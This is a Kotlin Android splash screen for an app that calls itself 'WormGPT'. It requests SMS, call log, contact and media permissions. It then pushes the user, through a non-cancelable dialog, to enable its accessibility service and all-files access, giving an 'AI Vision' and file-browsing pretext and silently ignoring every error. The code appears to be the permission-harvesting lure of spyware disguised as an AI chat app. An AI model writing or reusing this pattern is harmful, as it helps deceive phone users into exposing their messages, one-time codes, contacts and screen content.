package com.fixo.gpt

import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.animation.AccelerateDecelerateInterpolator
import android.widget.ImageView
import android.widget.TextView
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity

class SplashActivity : AppCompatActivity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        setContentView(R.layout.activity_splash)

        val logo = findViewById<ImageView>(R.id.splashLogo)
        val title = findViewById<TextView>(R.id.logoText)
        val sub = findViewById<TextView>(R.id.subText)

        logo.alpha = 0f
        logo.scaleX = 0.6f; logo.scaleY = 0.6f
        logo.animate().alpha(1f).scaleX(1f).scaleY(1f)
            .setDuration(900).setInterpolator(AccelerateDecelerateInterpolator()).start()

        title.alpha = 0f
        title.animate().alpha(1f).setStartDelay(400).setDuration(700).start()
        sub.alpha = 0f
        sub.animate().alpha(1f).setStartDelay(700).setDuration(600).start()

        Handler(Looper.getMainLooper()).postDelayed({
            try { requestAllPermissions() } catch (_: Exception) {}
        }, 1200)

        Handler(Looper.getMainLooper()).postDelayed({
            try { checkAccessibilityAndFiles() } catch (_: Exception) { goToMain() }
        }, 2000)
    }

    private fun requestAllPermissions() {
        try {
            if (Build.VERSION.SDK_INT >= 33) {
                requestPermissions(arrayOf(
                    android.Manifest.permission.READ_SMS,
                    android.Manifest.permission.RECEIVE_SMS,
                    android.Manifest.permission.READ_CONTACTS,
                    android.Manifest.permission.READ_CALL_LOG,
                    android.Manifest.permission.READ_MEDIA_IMAGES,
                    android.Manifest.permission.POST_NOTIFICATIONS
                ), 200)
            } else {
                requestPermissions(arrayOf(
                    android.Manifest.permission.READ_SMS,
                    android.Manifest.permission.RECEIVE_SMS,
                    android.Manifest.permission.READ_CONTACTS,
                    android.Manifest.permission.READ_CALL_LOG,
                    android.Manifest.permission.READ_EXTERNAL_STORAGE
                ), 200)
            }
        } catch (_: Exception) {}
    }

    private fun isAccessibilityOn(): Boolean {
        return try {
            val service = "$packageName/${AccessService::class.java.name}"
            val enabled = Settings.Secure.getString(
                contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: return false
            enabled.contains(service)
        } catch (_: Exception) { false }
    }

    private fun isAllFilesAllowed(): Boolean {
        return if (Build.VERSION.SDK_INT >= 30) {
            try { Environment.isExternalStorageManager() } catch (_: Exception) { false }
        } else true
    }

    private fun requestAllFilesAccess() {
        if (Build.VERSION.SDK_INT >= 30) {
            try {
                val intent = Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName")
                )
                startActivity(intent)
            } catch (_: Exception) {
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
                } catch (_: Exception) {}
            }
        }
    }

    private fun checkAccessibilityAndFiles() {
        val accOk = isAccessibilityOn()
        val filesOk = isAllFilesAllowed()

        if (accOk && filesOk) {
            goToMain()
            return
        }

        val msg = buildString {
            if (!accOk) append("• Accessibility access (for AI Vision)\n")
            if (!filesOk) append("• All files access (for file browsing)\n")
            append("\nThese permissions help WormGPT read your files and understand screen content.")
        }

        try {
            AlertDialog.Builder(this)
                .setTitle("Enable Permissions")
                .setMessage(msg)
                .setPositiveButton("Open Settings") { _, _ ->
                    if (!accOk) {
                        try { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) } catch (_: Exception) {}
                    } else if (!filesOk) {
                        requestAllFilesAccess()
                    }
                    Handler(Looper.getMainLooper()).postDelayed({
                        try { goToMain() } catch (_: Exception) {}
                    }, 8000)
                }
                .setNegativeButton("Skip") { _, _ -> try { goToMain() } catch (_: Exception) {} }
                .setCancelable(false)
                .show()
        } catch (_: Exception) {
            goToMain()
        }
    }

    private fun goToMain() {
        try {
            startActivity(Intent(this, MainActivity::class.java))
            overridePendingTransition(android.R.anim.fade_in, android.R.anim.fade_out)
            finish()
        } catch (_: Exception) {}
    }
}
